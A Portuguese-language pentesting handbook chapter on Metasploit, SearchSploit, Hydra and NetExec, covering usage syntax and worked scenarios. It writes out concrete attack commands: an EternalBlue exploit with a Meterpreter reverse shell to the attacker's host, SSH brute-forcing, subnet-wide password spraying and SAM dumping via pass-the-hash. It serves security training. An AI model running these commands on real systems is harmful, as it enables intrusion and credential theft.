---
description: "Ferramentas para exploração autorizada de serviços de rede, credenciais e bancos de dados."
---

# 5. Exploração de Serviços e Bancos de Dados

Esta fase representa o ponto de transição entre a identificação teórica de falhas e a obtenção prática de acesso não autorizado. O objetivo é operacionalizar as vulnerabilidades mapeadas nas fases anteriores através da execução de *exploits*, ataques de injeção e tentativas de autenticação, culminando no comprometimento inicial (*Initial Access*) de um serviço, host ou banco de dados.

| Ferramenta | Camada/escopo principal | Melhor aplicação | Principal cuidado | No Kali |
| --- | --- | --- | --- | --- |
| Metasploit Framework | Exploração modular e pós-exploração | Validar vulnerabilidades conhecidas de forma controlada | *Exploits* podem afetar a disponibilidade; use apenas no escopo autorizado | Já vem instalada |
| SearchSploit | Consulta *offline* ao Exploit-DB | Verificar se há *exploit* público para uma versão | Revise o código público antes de qualquer execução | Já vem instalada |
| Hydra | Autenticação *online* em serviços de rede | Testar senhas fracas em serviços expostos | Sujeito a *rate limiting*, bloqueio de contas e detecção por IDS/IPS | Já vem instalada |
| NetExec | *Active Directory* via SMB, WinRM, LDAP, MSSQL e SSH | Validar credenciais e privilégios em escala | Tentativas em massa podem bloquear contas e gerar alertas | Já vem instalada |

## 5.1 Metasploit Framework — v6.4.145 { #51-metasploit-framework }

<span class="tool-tag">vulnerabilidades</span> <span class="tool-tag">rede</span> <span class="tool-tag">terminal</span>

**Para que serve:** Verificar e validar vulnerabilidades conhecidas com uma grande biblioteca de módulos.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal |
| Licença | Livre (BSD-3-Clause) |
| Sistemas | Linux, Windows e macOS |
| No Kali | Já vem instalada (pacote `metasploit-framework`) |
| Site oficial | [metasploit.com](https://www.metasploit.com/) |
| Documentação | [docs.metasploit.com](https://docs.metasploit.com/) |

??? info "Como funciona"

    O Metasploit Framework, mantido pela Rapid7 e desenvolvido primariamente em Ruby, é a plataforma de exploração modular mais consolidada da indústria, estruturando o ciclo completo de um ataque em componentes reutilizáveis e interoperáveis.

    Em baixo nível, sua arquitetura é dividida em módulos de *exploits* (código que abusa de uma vulnerabilidade específica), *payloads* (a carga útil executada após o sucesso, ex: *reverse shells*), *encoders* (ofuscação de *payloads* para evasão de antivírus/IDS) e *auxiliary* (varreduras e utilitários que não necessariamente concedem acesso).

    O componente central de pós-exploração, o Meterpreter, é um *payload* avançado que opera inteiramente em memória (*in-memory*, sem tocar o disco), comunicando-se com o atacante através de um canal criptografado e extensível dinamicamente via carregamento de novas funcionalidades (*stagers* e *stages*) sem a necessidade de reconexão.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Biblioteca de *exploits* | Confirmar se vulnerabilidades conhecidas afetam um sistema. |
| Geração de *payloads* | Preparar testes controlados para vários sistemas. |
| Meterpreter | Demonstrar, em ambiente autorizado, o impacto de um acesso. |
| Banco de dados | Relacionar *hosts*, serviços e credenciais encontrados. |
| Módulos auxiliares | Fazer varreduras e verificações sem usar um *exploit*. |

**Escolha quando:** quiser validar vulnerabilidades em laboratório com uma grande biblioteca.

**Prefira outra quando:** só quiser saber se existe *exploit* público: use o [SearchSploit](#52-searchsploit).

**Sintaxe e Comandos Principais:**

```bash
# Inicialização da console interativa principal (requer banco de dados ativo)
msfconsole

# Dentro da console: busca, seleção e configuração de um módulo de exploit
search [termo_ou_cve]
use [caminho/do/exploit]
show options
set RHOSTS [IP_do_alvo]
set LHOST [IP_do_atacante]
set PAYLOAD [caminho/do/payload]
exploit

# Geração de um payload standalone (reverse shell) via msfvenom para entrega manual
msfvenom -p [payload] LHOST=[IP_atacante] LPORT=[porta] -f [formato_saida] -o [arquivo_saida]
```

**Exemplo Prático de Aplicação:**

- **Cenário:** Durante um *Internal Pentest*, o Nmap identificou que um servidor Windows Server 2008 legado (10.0.5.22) expõe a porta 445 com a assinatura vulnerável ao MS17-010 (EternalBlue). O objetivo é obter execução remota de código e estabelecer uma sessão interativa persistente para iniciar a fase de pós-exploração.
- **Comandos Executados:**

```bash
msfconsole -q
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.0.5.22
set LHOST 10.0.5.100
set PAYLOAD windows/x64/meterpreter/reverse_tcp
exploit
```

- **Resultado Esperado:** O módulo verificará a exploração da falha na pilha SMBv1 do kernel, injetará o *shellcode* correspondente e estabelecerá um *handler* na porta configurada. Ao concluir com sucesso, uma sessão Meterpreter (meterpreter >) será apresentada no terminal, concedendo ao analista execução de comandos com privilégios de SYSTEM diretamente na memória do processo comprometido, sem qualquer gravação em disco.

## 5.2 SearchSploit — exploitdb 2026-06-09 { #52-searchsploit }

<span class="tool-tag">vulnerabilidades</span> <span class="tool-tag">terminal</span>

**Para que serve:** Pesquisar, sem internet, *exploits* e provas de conceito publicados no Exploit-DB.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal |
| Licença | Livre (GPL-2.0 ou posterior) |
| Sistemas | Linux, Windows e macOS |
| No Kali | Já vem instalada (pacote `exploitdb`) |
| Site oficial | [gitlab.com/exploit-database/exploitdb](https://gitlab.com/exploit-database/exploitdb) |
| Documentação | [exploit-db.com/searchsploit](https://www.exploit-db.com/searchsploit) |

??? info "Como funciona"

    O SearchSploit é a ferramenta de linha de comando oficial para consulta *offline* ao *Exploit Database* (Exploit-DB), desenvolvida em *shell script* e Python, mantida pela Offensive Security. Em baixo nível, ela opera sobre uma cópia local espelhada (via Git) de todo o repositório de *exploits*, *shellcodes* e artigos técnicos do Exploit-DB, eliminando a dependência de conectividade com a internet durante engajamentos em redes segmentadas ou *air-gapped*.

    As consultas são processadas através de um índice de metadados estruturado em CSV (files_exploits.csv), permitindo buscas rápidas por título, plataforma, tipo de vulnerabilidade ou identificador CVE, retornando o caminho exato do código-fonte do *exploit* correspondente no sistema de arquivos local para inspeção ou execução imediata.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Consulta *offline* | Pesquisar no Exploit-DB sem enviar buscas pela internet. |
| Filtros | Encontrar registros por título, CVE, plataforma ou tipo. |
| Cópia do código | Ler e estudar a prova de conceito no diretório atual. |
| Correlação com o Nmap | Relacionar versões encontradas a registros públicos. |

**Escolha quando:** quiser saber se existe *exploit* público para uma versão.

**Prefira outra quando:** quiser validar a falha com módulos prontos: use o [Metasploit Framework](#51-metasploit-framework).

**Sintaxe e Comandos Principais:**

```bash
# Busca textual simples por um serviço, produto ou versão específica
searchsploit [termo_de_busca]

# Busca restrita a um identificador CVE específico
searchsploit --cve [numero_do_cve]

# Exibição do código-fonte completo do exploit diretamente no terminal
searchsploit -x [caminho_do_exploit]

# Cópia do exploit e de seus arquivos associados (mirror) para o diretório atual
searchsploit -m [caminho_do_exploit]
```

**Exemplo Prático de Aplicação:**

- **Cenário:** Após uma varredura com Nmap revelar que um servidor expõe o *ProFTPD* na versão 1.3.5, o analista precisa verificar rapidamente, sem depender de acesso à internet (rede isolada do cliente), se existe um *exploit* público documentado para essa versão específica antes de tentar o desenvolvimento manual de um vetor de ataque.
- **Comandos Executados:**

```bash
searchsploit proftpd 1.3.5
searchsploit -m unix/remote/36803.py
```

- **Resultado Esperado:** O SearchSploit retornará uma listagem tabular incluindo o *exploit* "ProFTPD-1.3.5 - Backdoor Command Execution" com seu caminho local correspondente. O segundo comando copiará o *script* Python do *exploit* (36803.py) para o diretório de trabalho atual, permitindo que o analista inspecione o código, ajuste o IP alvo diretamente na variável do *script* e o execute para obter uma *shell* reversa através do *backdoor* introduzido na *build* comprometida do servidor.

## 5.3 Hydra — v9.7 { #53-hydra }

<span class="tool-tag">senhas</span> <span class="tool-tag">rede</span> <span class="tool-tag">terminal</span>

**Para que serve:** Testar a força de senhas em serviços de rede com autenticação, como SSH e FTP.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal (gráfica com o xHydra) |
| Licença | Livre (AGPL-3.0) |
| Sistemas | Linux, macOS, BSD, Solaris e Windows (Cygwin) |
| No Kali | Já vem instalada (pacote `hydra`) |
| Site oficial | [github.com/vanhauser-thc/thc-hydra](https://github.com/vanhauser-thc/thc-hydra) |
| Documentação | [README do projeto](https://github.com/vanhauser-thc/thc-hydra#readme) |

??? info "Como funciona"

    O Hydra (THC-Hydra) é uma ferramenta de ataque de força bruta e dicionário *online*, escrita em C, projetada para testar credenciais de autenticação contra uma vasta gama de protocolos e serviços de rede em tempo real.

    Em baixo nível, sua arquitetura é fundamentada em *módulos de protocolo* independentes e um núcleo altamente paralelizado baseado em *threads* (pthreads), que estabelece múltiplas conexões TCP/UDP simultâneas contra o serviço alvo, submetendo combinações de usuário/senha e analisando o código de retorno ou a mensagem de resposta do *daemon* (ex: "530 Login incorrect" via FTP, ou o código de status HTTP de um formulário web) para inferir o sucesso ou falha da tentativa.

    Diferente de ataques *offline* contra hashes, o Hydra interage diretamente com o serviço em produção, tornando-o suscetível a mecanismos de defesa como *rate limiting*, *account lockout* e detecção por IDS/IPS.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Muitos protocolos | Avaliar senhas em mais de 50 protocolos, como SSH, FTP e RDP. |
| Execução paralela | Ajustar quantas tentativas ocorrem ao mesmo tempo. |
| Listas combinadas | Testar pares de usuário e senha ou padrões de caracteres. |
| Formulários web | Avaliar páginas de *login*, reconhecendo mensagens de falha. |
| Retomada e ritmo | Continuar testes interrompidos e controlar o intervalo entre tentativas. |

**Escolha quando:** quiser avaliar senhas em serviços de rede variados.

**Prefira outra quando:** o ambiente for Windows ou *Active Directory*: use o [NetExec](#54-netexec-nxc).

**Sintaxe e Comandos Principais:**

```bash
# Ataque de dicionário contra um serviço SSH utilizando um usuário fixo e uma wordlist de senhas
hydra -l [usuario] -P [wordlist_senhas.txt] [IP_do_alvo] ssh

# Ataque combinando listas de usuários e senhas contra um serviço FTP, com paralelismo elevado
hydra -L [usuarios.txt] -P [senhas.txt] -t 64 [IP_do_alvo] ftp

# Ataque de força bruta contra um formulário de login web (HTTP POST), identificando a string de falha
hydra -l [usuario] -P [wordlist_senhas.txt] [alvo.com] http-post-form "/login:usuario=^USER^&senha=^PASS^:F=Login invalido"
```

**Exemplo Prático de Aplicação:**

- **Cenário:** Durante um *Internal Pentest*, o analista identifica um servidor com o serviço SSH exposto (10.0.5.30) e, através de OSINT prévio, obteve uma lista de nomes de usuários corporativos plausíveis. O objetivo é validar se algum desses usuários utiliza senhas fracas presentes em uma *wordlist* de senhas vazadas conhecidas (rockyou.txt), respeitando um limite de paralelismo para não disparar o bloqueio de conta configurado no *Active Directory*.
- **Comando Executado:**

```bash
hydra -L usuarios_corporativos.txt -P /usr/share/wordlists/rockyou.txt -t 4 -f 10.0.5.30 ssh
```

- **Resultado Esperado:** O Hydra iniciará tentativas sequenciais e controladas (4 *threads* simultâneas) contra o serviço SSH. Assim que uma combinação válida for encontrada, a opção -f interromperá imediatamente toda a execução, exibindo no terminal a mensagem "*login: [usuario] password: [senha]*", fornecendo credenciais válidas para acesso inicial autenticado ao servidor sem a necessidade de exploração de vulnerabilidades de software.

## 5.4 NetExec (NXC) — v1.5.1 { #54-netexec-nxc }

<span class="tool-tag">active-directory</span> <span class="tool-tag">rede</span> <span class="tool-tag">senhas</span> <span class="tool-tag">terminal</span>

**Para que serve:** Avaliar credenciais, permissões e configurações em redes Windows e *Active Directory*.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal |
| Licença | Livre (BSD-2-Clause) |
| Sistemas | Linux, Windows e macOS |
| No Kali | Já vem instalada (pacote `netexec`) |
| Site oficial | [github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec) |
| Documentação | [netexec.wiki](https://www.netexec.wiki/) |

??? info "Como funciona"

    O NetExec, sucessor direto e mantido ativamente do descontinuado CrackMapExec (CME), é um *framework* de exploração e enumeração pós-comprometimento para ambientes *Active Directory*, desenvolvido em Python. Sua arquitetura é centrada na automação de tarefas administrativas em escala através dos protocolos SMB, WinRM, MSSQL, SSH e LDAP.

    Em baixo nível, a ferramenta implementa os protocolos de autenticação NTLM e Kerberos de forma nativa (sem depender de binários do sistema como o *smbclient*), permitindo a validação massiva e paralela de credenciais (senhas em texto claro, hashes NTLM ou tíquetes Kerberos) contra centenas de *hosts* simultaneamente.

    Sua extensibilidade modular embute funcionalidades avançadas de pós-exploração, como a extração remota do banco SAM/LSA, execução de comandos via WMI/SMBExec e coleta de dados para posterior análise de caminhos de ataque no BloodHound.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Validação de credenciais | Saber em quais máquinas uma credencial é aceita, por SMB, WinRM, LDAP, MSSQL e SSH. |
| Autenticação por *hash* ou tíquete | Avaliar a exposição de NTLM e Kerberos sem a senha em texto. |
| Execução remota | Demonstrar o que um acesso permitiria em cada máquina. |
| Leitura de credenciais locais | Verificar quais *hashes* ficam expostos em SAM e LSA. |
| Módulos | Acrescentar tarefas, como coleta para o BloodHound ou busca em compartilhamentos. |

**Escolha quando:** quiser avaliar credenciais e permissões em muitas máquinas Windows.

**Prefira outra quando:** precisar testar senhas em protocolos variados: use o [Hydra](#53-hydra).

**Sintaxe e Comandos Principais:**

```bash
# Validação de uma única credencial contra um bloco de rede via SMB, identificando hosts com admin local
nxc smb [bloco_IP_ou_CIDR] -u [usuario] -p [senha]

# Ataque de password spraying com uma lista de usuários contra uma única senha, sinalizando sucesso de admin
nxc smb [bloco_IP_ou_CIDR] -u [usuarios.txt] -p [senha_unica] --continue-on-success

# Execução remota de um comando em hosts autenticados com sucesso via SMB
nxc smb [IP_do_alvo] -u [usuario] -p [senha] -x [comando_a_executar]

# Extração remota do banco de credenciais SAM utilizando hash NTLM (pass-the-hash) em vez da senha
nxc smb [IP_do_alvo] -u [usuario] -H [hash_ntlm] --sam
```

**Exemplo Prático de Aplicação:**

- **Cenário:** Após a obtenção de uma credencial de usuário de domínio de baixo privilégio através de um ataque de *phishing*, o analista precisa verificar rapidamente em qual dos 200 servidores da rede corporativa (10.0.0.0/24) essa credencial concede privilégios administrativos locais, um passo essencial para identificar o próximo alvo de movimentação lateral.
- **Comando Executado:**

```bash
nxc smb 10.0.0.0/24 -u joao.silva -p 'Senha@2024' --continue-on-success
```

- **Resultado Esperado:** O NetExec tentará autenticar via SMB em cada *host* vivo da sub-rede simultaneamente. Para cada tentativa bem-sucedida, o terminal exibirá a linha correspondente em verde; caso a credencial também conceda privilégios administrativos locais naquele *host* específico, a ferramenta destacará explicitamente a marcação (Pwn3d!) ao lado do resultado, indicando um alvo prioritário e imediato para técnicas de *pass-the-hash* ou execução remota de comandos.
